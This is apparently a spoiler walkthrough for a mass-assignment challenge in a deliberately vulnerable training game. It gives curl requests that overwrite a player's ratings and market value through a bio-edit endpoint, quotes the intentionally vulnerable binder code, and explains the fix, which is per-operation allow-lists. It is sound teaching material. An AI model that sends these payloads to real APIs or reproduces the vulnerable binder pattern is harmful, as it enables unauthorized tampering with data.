# Self-scouted wonderkid (`mass-assignment-player-ratings`) — SPOILER

> [!WARNING]
> Spoiler: this is the full solution. Try the in-app hints first.

**Difficulty:** 2★ · **Category:** mass-assignment · **OWASP:** A08:2025 · **CWE:** CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)

## Goal

Change a player's ratings or market value. Bios are a community wiki that any logged-in manager may edit, but ratings and market values are set by the scouting department and no manager-facing feature changes them.

## Walkthrough

All requests use the API at `http://127.0.0.1:3000` (the full stack; use `:3001` for `npm run dev`). The example uses player 24, Dominic Sutcliffe, a 17-year-old forward rated 69. Any player works.

1. Register a manager and keep the token:

   ```bash
   TOKEN=$(curl -s http://127.0.0.1:3000/api/auth/register \
     -H 'Content-Type: application/json' \
     -d '{"username":"wonder_scout","email":"scout@example.test","password":"wonder-scout-1","locale":"en"}' \
     | jq -r .token)
   ```

2. **Recon: what does the UI send?** Open a player's page, use *Edit the biography* and save with the browser's network tab open. The page sends `PUT /api/players/24/bio` with only the bio:

   ```json
   { "bio": { "en": "…", "es": "…" } }
   ```

   The response is the full player detail, the same object `GET /api/players/24` returns:

   ```bash
   curl -s http://127.0.0.1:3000/api/players/24 | jq '{bio: (.bio | map_values(.[0:30])), ratings, market_value}'
   ```

   ```json
   {
     "bio": { "en": "Bournemouth signed Dominic Sut", "es": "…" },
     "ratings": { "pace": 66, "shooting": 72, "passing": 56, "dribbling": 69, "defending": 30, "physical": 66, "overall": 69 },
     "market_value": 4200000
   }
   ```

   The request body and the response share a shape: `bio` is an object with `en`/`es`, exactly as in the response. That suggests the server reads the request with the same structure it uses for the whole player.

3. **Probe with flat keys.** The obvious first try is to add a rating at the top level. It is silently ignored:

   ```bash
   curl -s -X PUT http://127.0.0.1:3000/api/players/24/bio \
     -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
     -d '{"bio":{"en":"Rising star."},"overall":99}' | jq '.ratings.overall'
   ```

   ```json
   69
   ```

4. **Send the ratings where the response keeps them.** Copy the `ratings` object (and `market_value`) from the detail response into the update, then change the numbers:

   ```bash
   curl -s -X PUT http://127.0.0.1:3000/api/players/24/bio \
     -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
     -d '{"bio":{"en":"Generational talent."},
          "ratings":{"pace":99,"shooting":99,"dribbling":99,"overall":99},
          "market_value":250000000}' | jq '{ratings, market_value}'
   ```

   ```json
   {
     "ratings": { "pace": 99, "shooting": 99, "passing": 56, "dribbling": 99, "defending": 30, "physical": 66, "overall": 99 },
     "market_value": 250000000
   }
   ```

   The stats change and the challenge flips to solved. Values are validated (ratings are whole numbers from 1 to 99, the market value a whole number of euros, 0 or more), so out-of-range numbers get a 400 instead.

5. **Impact.** The teenager now heads the rankings and is the most valuable player in the game:

   ```bash
   curl -s 'http://127.0.0.1:3000/api/players?page_size=1' | jq '.items[0] | {display_name, overall}'
   curl -s 'http://127.0.0.1:3000/api/players?sort=market_value&page_size=1' | jq '.items[0] | {display_name, market_value}'
   ```

   In a real game this is how you would pump up a player you own before selling, or quietly wreck a rival's star by setting every rating to 1.

## Why it works

The vulnerability is in `apps/api/src/routes/players.ts`. `PUT /api/players/:id/bio` used to read `bio.en` and `bio.es` and nothing else. It was refactored to share a generic "player update" helper, `playerUpdate()`, whose field map (`PLAYER_FIELDS`) covers every editable column of `players`. It mirrors the detail response, so it reads `bio.en`/`bio.es`, `ratings.<name>` and `market_value`:

```ts
const PLAYER_FIELDS: Record<string, (b: Record<string, unknown>) => unknown> = {
  bio_en: (b) => (isPlainObject(b.bio) && b.bio.en !== undefined ? bioText('en', b.bio.en) : undefined),
  bio_es: (b) => (isPlainObject(b.bio) && b.bio.es !== undefined ? bioText('es', b.bio.es) : undefined),
  ...Object.fromEntries(RATING_COLUMNS.map((col) => [col, (b) => /* b.ratings[col], 1-99 */])),
  market_value: (b) => /* b.market_value, safe integer >= 0 */,
};

// VULN(mass-assignment-player-ratings): the bio editor reuses this generic helper,
// whose field map covers every editable column of `players`, not only the bio
// (CWE-915 / A08:2025). ...
function playerUpdate(b: Record<string, unknown>): PlayerUpdate { /* applies every field present in the body */ }
```

and the bio route calls it on the raw body:

```ts
router.put('/:id/bio', requireAuth, async (req, res) => {
  const update = playerUpdate(body(req));
  // UPDATE players SET <every column present in the body>, bio_updated_by = ..., bio_updated_at = now() ...
});
```

Validation and SQL are both fine: values are type- and range-checked and fully parameterised, and column names only come from the map. The mistake is in **which fields this endpoint may change**. The route's purpose ("anyone may edit the wiki bio") has a much narrower set of writable fields than the data model it binds to. Reusing a model-wide binder gives every caller of the bio route the power of the most privileged caller of the helper. Nobody wrote "managers may edit ratings"; it came along for free.

This is mass assignment (also called auto-binding or object injection): client-supplied properties are bound onto an internal object without restricting them to the ones this operation should accept. The OWASP API Security Top 10 calls it Broken Object Property Level Authorization (API3:2023). In the OWASP Top 10:2025 it falls under A08 Software or Data Integrity Failures, because the server trusts data whose integrity it never checked.

Two things make it easy to find:

- The request mirrors the response, and the response shows every property (`ratings`, `market_value`), so the attacker knows both the names and where to put them.
- Unknown keys are ignored but known ones are applied, and the response reflects the result straight away.

## How to fix it

Give the bio route its own input type that only contains what it may change, and keep the generic helper for trusted callers (an admin or data-import tool behind its own authorisation check), if at all:

```ts
/** What a manager may change through the community bio editor. Nothing else. */
const BIO_FIELDS = {
  bio_en: (b: Record<string, unknown>) => (isPlainObject(b.bio) && b.bio.en !== undefined ? bioText('en', b.bio.en) : undefined),
  bio_es: (b: Record<string, unknown>) => (isPlainObject(b.bio) && b.bio.es !== undefined ? bioText('es', b.bio.es) : undefined),
};

router.put('/:id/bio', requireAuth, async (req, res) => {
  const b = body(req);
  if (!isPlainObject(b.bio)) throw badRequest('Expected { bio: { en?, es? } }', 'VALIDATION_ERROR');
  const sets: string[] = [];
  const values: unknown[] = [];
  for (const [column, read] of Object.entries(BIO_FIELDS)) {
    const value = read(b);
    if (value === undefined) continue;
    values.push(value);
    sets.push(`${column} = $${values.length}`);
  }
  // ...
});
```

Even better, validate the body against a schema such as `{ bio: { en?: string, es?: string } }` with `additionalProperties: false` and reject anything else with a 400.

General guidance:

- **One input type (DTO) per operation**, holding only the fields that operation may change. Don't bind requests to the database row or to a model-wide "update" helper.
- Shared helpers should take the list of allowed fields as a parameter (`applyUpdate(body, ['bio_en', 'bio_es'])`), so each caller states its own allow-list.
- Decide authorisation per property, not only per object: "may edit this player" is not the same as "may edit every column of this player".
- Add a test for each endpoint that tries to write the sensitive properties of the object it touches.

## References

- OWASP Top 10:2025 — A08 Software or Data Integrity Failures: <https://owasp.org/Top10/2025/>
- CWE-915: Improperly Controlled Modification of Dynamically-Determined Object Attributes: <https://cwe.mitre.org/data/definitions/915.html>
- OWASP API Security Top 10 2023 — API3:2023 Broken Object Property Level Authorization: <https://owasp.org/API-Security/editions/2023/en/0xa3-broken-object-property-level-authorization/>
- OWASP Cheat Sheet Series — Mass Assignment: <https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html>
- PortSwigger Web Security Academy — Mass assignment vulnerabilities: <https://portswigger.net/web-security/api-testing#mass-assignment-vulnerabilities>
